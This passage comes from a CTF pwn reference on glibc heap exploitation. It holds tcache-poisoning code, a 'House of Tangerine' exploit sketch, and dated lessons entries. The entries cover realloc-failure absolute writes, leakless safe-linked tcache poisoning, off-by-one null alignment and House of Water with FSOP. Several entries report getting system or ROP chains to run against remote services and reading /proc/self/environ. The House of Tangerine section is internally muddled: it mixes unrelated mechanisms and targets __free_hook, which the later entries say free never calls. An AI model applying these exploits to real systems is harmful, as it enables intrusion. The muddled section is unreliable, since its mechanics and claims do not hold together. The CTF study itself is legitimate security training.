r = calloc(1, 0x40)  # 2.39: fresh chunk via _int_malloc, tcache state unchanged
#    On 2.41+ calloc pops from tcache and zero-fills: if it reuses a chunk you
#    still hold a dangling pointer to, the in-memory key field is cleared to 0,
#    so a stale free passes the e->key != tcache_key fast check.

# 5. Classic tcache poisoning after bypass:
#    Free -> edit fd (mangled) -> malloc -> malloc returns target
free(p)
edit(p, p64((target ^ (p_addr >> 12))))  # mangle fd at +0x00
malloc(0x40)  # pop p
malloc(0x40)  # returns target → arbitrary write
```

**Key takeaways for CTF (2024+):**
- Always consider `key at +0x08` when crafting fake tcache chunks — zero it or set to non-key value before second free.
- Count 7: after 7 frees of same size, the 8th free leaks to unsorted/fastbin — useful to force largebin path (see Largebin Attack).
- `calloc` bypasses tcache on 2.39 (through 2.40): challenge allocations via `calloc` never touch tcache state, which makes calloc handy for grooming without disturbing counts/keys. Starting with 2.41, `calloc` shares the tcache path (`tcache_try_malloc`), so tcache poisoning works through `calloc` too — but you must account for the implicit `memset(0)` clobbering the next/key fields.

---

## House of Tangerine — tcache Count + Unsorted Bin Variant

**When to use:** glibc 2.39 (Ubuntu 24.04) where tcache count is 7 and `calloc` bypasses tcache (`__libc_calloc` goes straight to `_int_malloc`). House of Tangerine bridges tcache and unsorted bin to get arbitrary write without a direct overflow into `fd`.

**Vulnerability requirements:** UAF or off-by-one that can corrupt the `counts[]` byte or leak heap, plus ability to allocate large chunks.

**Core idea:**
1. Fill tcache bin (count 7) for size `0x40` so next `free(0x40)` goes to unsorted bin instead of tcache.
2. Use UAF to corrupt the tcache count byte for another size (or the same size) to `0xff`, allowing an extra `malloc` to underflow the count and later write out-of-bounds via tcache stash.
3. Free a large chunk (>0x400) that lands in unsorted bin, then allocate to trigger largebin sorting that writes `main_arena` to a tcache `next` pointer.

**Minimal exploit sketch:**

```python
# 1. Fill tcache 0x40 count to 7
chunks = [malloc(0x40) for _ in range(8)]
for c in chunks[:7]:
    free(c)                      # tcache count = 7 (full)
free(chunks[7])                  # 8th free → unsorted bin (not tcache)
# chunks[7] now in unsorted with fd/bk = main_arena+...

# 2. Corrupt tcache count for 0x40 to 0xff via UAF on tcache_perthread_struct
#    tcache_perthread_struct is allocated at heap base via first malloc
#    Overflow from adjacent chunk into counts[bin_index] byte
edit(overflow_chunk, p16(0xffff))  # set count byte to large value

# 3. Drain tcache to trigger stashing unlink (see tcache Stashing Unlink Attack)
#    Now malloc from largebin will stash remaining chunks into tcache,
#    and corrupted count allows writing main_arena pointer to arbitrary target
for _ in range(7):
    malloc(0x40)

# 4. Corrupt unsorted chunk's bk to target-0x10
edit(unsorted_chunk, bk=target-0x10)
malloc(0x40)  # stashes bk → target gets linked into tcache → next malloc returns target
malloc(0x40)
pwn = malloc(0x40)  # == target → arbitrary write (e.g., __free_hook / _IO_list_all)
```

**Why 2.39 matters:** On 2.39, `calloc` bypasses tcache, so House of Tangerine's `count` corruption can be stabilized with `calloc` allocations that don't affect counts. On 2.41+, `calloc` shares the tcache path and decrements the same `counts[]` entry, so the attacker must account for it or use `count 7` saturation to force the unsorted bin path explicitly.

**References:** House of Tangerine — 2024 CTF, glibc 2.39 adaptation of House of Muney / tcache stash.

For CTF-specific UAF, tcache, and custom-allocator writeup variants, continue in [heap-techniques-2.md](heap-techniques-2.md).

## Failed realloc Fill-Loop Absolute Write

When a failed `realloc` NULLs a global array pointer, the subsequent fill loop can become an absolute write at `index * stride`; decimal floats can supply raw 32-bit field values.

- Date: 2026-11-25
- Challenge type: Heap clone-array manager using realloc, a global pointer/count pair, and clone fields parsed as decimal floats
- Symptom / obstacle: The only write primitive was the clone-fill loop after a failed realloc. The target was a GOT entry holding a libc function, and the replacement pointer's low 32 bits could not be supplied through the integer ID field.
- What failed and why: Requesting the oversized allocation from an empty array made realloc return NULL and the loop start at index 0, writing to address 0. Reading the process maps before the exec completed selected the shell's libc base, so the computed float inputs targeted the wrong address.
- What worked: Allocated a first batch equal to target/stride so old_count made the first post-failure write land on the global pointer/count pair. Requested an allocation beyond the memory limit so realloc failed and the global became NULL; the clone written at the target set the pointer to the GOT-adjacent address and the count to 1 via a denormal float whose stored bits were 1, exiting the loop. A second edit modified only the weight field at the function's GOT slot; the decimal float was chosen so the fixed multiplication stored exactly the low 32 bits of system. The high 32 bits already matched libc, so the next strcmp call executed system with the supplied line.
- Generalizable rule and prerequisites: When a failed realloc assigns NULL to a global array pointer and the fill loop writes ptr[i] fields at i*stride, the loop becomes an absolute write: set the pre-failure count to target/stride so the first post-failure write lands on the target, and corrupt the count to exit. Fields parsed as floats can act as raw 32-bit stores when decimal inputs are chosen so the post-conversion bits equal the target.

[Verified evidence](../training/lessons/ctf-pwn/lessons.md#ctf-pwn-2026-11-25-realloc-failure-turns-a-fill-loop-into-an-absolute-write---realloc-failure-turns-a-fill-loop-into-an-absolute-write).

---

## No-Leak Safe-Linked Tcache Poison via Two Freed Chunks

Delta over the safe-linking formula above: with only 8-byte UAF tcache-fd leaks, free two same-size chunks and resolve the head page from the tail's NULL-mangled fd and the head's mangled fd; poison the head, not the tail.

- Date: 2026-12-03
- Challenge type: 64-bit non-PIE menu heap challenge with malloc(0x80) roots, UAF 8-byte read, unchecked grow length, and a global array of {data,length,alive,species} structs; glibc 2.43 tcache with safe-linking, per-bin counts, and alignment checks
- Symptom / obstacle: The tcache next pointer is safe-linked and the UAF read only exposes the first 8 bytes of a freed chunk. Poisoning the tcache head needs its chunk>>12 key, but the head's stored next points at the tail chunk, so neither the head nor the tail address is known directly. A fake chunk placed at the slot's own data field is also erased: the wrapper memsets the malloc result and then reloads the field, so the later read uses NULL.
- What failed and why: Targeting &root_garden[2] directly made malloc return that address, but memset(0x80) zeroed root_garden[2].data at the same address; the code reloads the pointer after memset and the initial-data read crashed on NULL. Poisoning the tail chunk instead leaves the tcache count at zero when the tail is popped, so the next malloc never consults tcache and does not return the target.
- What worked: Plant three contiguous roots A,B,C, free B then C (head C -> tail B, count 2), and inspect both freed chunks. The tail fd is B>>12 (NULL-mangled); the head fd is B^(C>>12). Try C_page in {LB, LB+1}, compute Bc=LC^C_page, and keep the candidate with Bc>>12==LB and the matching low-12-bit page-crossing condition; C=B+0x90. Overflow live A to preserve both chunk sizes and set C->next = target ^ C_page, where target=0x4040b0 is 16-byte aligned and exactly 0x80 bytes before root_garden[2].data. Plant D pops C (count 2->1); plant E pops target (count was 1). Because memset(target,0,0x80) ends exactly before the slot's data field, the reloaded pointer survives; the 127-byte initial-data read then forges root_garden[0] with data=atoi@GOT, length=8, alive=1. grow_root(0) writes the leaked win address over atoi@GOT and the next menu read_int calls it.
- Generalizable rule and prerequisites: Prerequisites: glibc 2.32+ safe-linking; a UAF that prints 8 bytes from at least two freed same-size tcache chunks; a live chunk before them for the overflow; and a fixed-address, 16-byte-aligned fake-chunk target. Use the tail's NULL-mangled fd for B>>12 and the head's fd for B^(C>>12), resolve the head page via C=B+0x90 and the page-crossing test, and poison the head so the tcache count is still nonzero when the target is popped. If the program memsets a returned fake chunk before reloading a struct pointer field, target 0x80 bytes before that field so the memset ends before it; targeting the field zeroes it and the reload reads NULL.

- Confirmed helpful uses:
  - 2026-12-05 | Remote glibc 2.44 heap menu: a cached view pointer gave UAF read/write; freeing two 0x50 chunks exposed the tail partial fd and the head fd, the page-crossing check resolved the tail chunk, and poisoning the head returned the program's global steps array so carved entries forged descriptors | observed_output: The poisoned head made malloc return the global steps array; forged pointer/length descriptors gave arbitrary read/write, and the SROP open/read/write chain read /proc/self/environ and exposed the flag environment variable (value omitted); reproduced independently twice against the remote service

[Verified evidence](../training/lessons/ctf-pwn/lessons.md#ctf-pwn-2026-12-03-safe-linked-tcache-poison-without-a-heap-leak---safe-linked-tcache-poison-without-a-heap-leak).

---

## Off-by-One Null Target vs malloc_usable_size Alignment

Delta over House of Einherjar above: compare `ptr + null_offset` with `malloc_usable_size` first; request modulo 16 equal to 8 puts the null on `next->size`, while modulo 16 equal to 0 leaves it on `next->prev_size`.

- Date: 2026-12-03
- Challenge type: 64-bit non-PIE heap menu challenge (8 slots, malloc 0x80 or 0x100) with an edit null write at ptr plus the read length and a claimed Einherjar/tcache chain to __free_hook
- Symptom / obstacle: The edit's null was expected to corrupt the next chunk's size field, enabling House of Einherjar and tcache poisoning, but the actual target was the next chunk's prev_size. The package also had no remote service or flag file and ran on a modern glibc with 16-entry tcache bins.
- What failed and why: Assuming ptr plus the request is the end of the usable region. For requests that are multiples of 16 (0x80, 0x100), malloc_usable_size is request plus 8, so ptr plus request is still 8 bytes inside the usable area and hits next->prev_size; only request modulo 16 equal to 8 (for example 0x78 or 0xf8) makes usable size equal the request and puts the null on next->size. The prev_size write is inert: a non-tcache free of the predecessor rewrites prev_size and clears PREV_INUSE in the same operation, and allocation restores PREV_INUSE on the paths tested. A __free_hook target also failed because the modern glibc kept the symbol but free never calls it, and the 8-slot program cannot fill the default 16-entry tcache bins to force the needed slow path.
- What worked: Verified the target with gdb: a 0x80-byte edit of a small sign at user address 0x405010 wrote the null at 0x405090, the next chunk's prev_size, while the next size field was at 0x405098. Measured malloc_usable_size: 0x78 gives 0x78, 0x80 gives 0x88, 0xf8 gives 0xf8, 0x100 gives 0x108. Checked dlsym(RTLD_DEFAULT, __free_hook) and disassembled __libc_free to show the hook is not referenced. An independent run fuzzed 3,000 sessions of 200 menu operations across tcache_count values 16, 8, 7, 4, 2, 1, and 0 with no overlapping allocation and no allocator abort. Concluded the shipped rebuild lacks the described primitive; the task was abandoned without a flag.
- Generalizable rule and prerequisites: Before building an off-by-one-null heap exploit, compare ptr plus the program's null offset with malloc_usable_size: request modulo 16 equal to 8 (0x78/0xf8) puts the null on the next chunk's size and enables Einherjar or poison-null, while request modulo 16 equal to 0 leaves 8 usable bytes, so the null lands on next->prev_size; glibc rewrites prev_size together with PREV_INUSE, so verify the exact target in gdb first. Prerequisite: the null offset is the request or read length, not malloc_usable_size.

- Confirmed helpful uses:
  - 2026-12-05 | Appending off-by-one with request=newlen+8: newlen%16==0 makes request%16==8, predicting the next-chunk size target from the request alignment before gdb | executed_payload: The one-byte overwrite of a following chunk size low byte drove a fake-size tcache free and overlapping allocations; the remote exploit read the flag on three independent connections (specialist twice, lead once)
  - 2026-12-05 | Remote glibc 2.44 heap menu: an accent null at data[len] with len mod 16 equal to 8 targeted the following chunk size; 16 same-size tcache fillers forced the free into consolidation, and three Einherjar tickets provided arbitrary reads plus a final ORW chain | observed_output: The predicted next-chunk size corruption consolidated and produced overlapping allocations across three poison tickets; the remote ROP open/read/write printed /proc/self/environ and the flag environment variable (value omitted)

[Verified evidence](../training/lessons/ctf-pwn/lessons.md#ctf-pwn-2026-12-03-off-by-one-null-target-depends-on-request-alignment---off-by-one-null-target-depends-on-request-alignment).

---

## House of Water: Leakless Heap Takeover on glibc 2.40

A leakless heap takeover distinct from House of Tangerine above: forge a chunk inside `tcache_perthread_struct`, link it into the unsorted bin with 2-byte partial overwrites, force a stdout libc leak, then use House of Apple 2.

- Date: 2026-12-04
- Challenge type: Heap menu pwn with create/update/delete, double-free/UAF and offset edits, no show primitive, glibc 2.40, full RELRO/PIE/NX/canary
- Symptom / obstacle: No output primitive and no leak; malloc hooks removed; safe-linking blocks direct tcache poisoning; both heap control and a libc leak were needed before FSOP
- What failed and why: Direct tcache poisoning needed a heap address; glibc error messages went to stderr, which the service did not connect to the socket; __free_hook/__malloc_hook symbols existed but were not referenced by malloc/free
- What worked: House of Water from how2heap/corgi.rip: double-free a 0x660 chunk, remainder it, use a 0x10 offset to obtain start_M=start-0x10 and end_M=end-0x10, forge a fake chunk at heap_base+0x80 inside tcache_perthread_struct with size 0x10001 from counts[60]/[61], fd/bk from freeing end_M/start_M into the 0x20/0x30 bins, and a valid fake chunk 0x10000 ahead, then link it into the unsorted bin with 2-byte partial overwrites of start->fd and end->bk; malloc then returns the tcache_perthread_struct. Next, partial-overwrite a 0x30 bin entry to _IO_2_1_stdout_ and set _flags 0xfbad3887 plus the low byte of _IO_write_base to 0 to force a libc leak on the next menu flush. Finally House of Apple 2: point a 0x3e0 bin at stdout, allocate 0x3d8, forge the wide-file fields so _wide_vtable->doallocate is system and the command sits in _flags; the next stdout flush runs system. The heap 4-bit nibble and the libc page nibble are brute-forced, about 1/256 per connection, and retried across a fork-per-connection service
- Generalizable rule and prerequisites: Use House of Water when a heap menu has a double-free/UAF and precise offset edits but no show primitive on glibc 2.35+: forge a chunk in tcache_perthread_struct, link it into the unsorted bin with partial overwrites, hijack tcache to _IO_2_1_stdout_ for a forced libc leak, then use House of Apple 2 for FSOP, brute-forcing the two 4-bit address nibbles across fork-per-connection retries. Prerequisites: glibc 2.35+, a free/edit primitive with offset control, and a service that forks per connection

[Verified evidence](../training/lessons/ctf-pwn/lessons.md#ctf-pwn-2026-12-04-house-of-water-leakless-heap-takeover-on-glibc-2-40---house-of-water-leakless-heap-takeover-on-glibc-240).

---
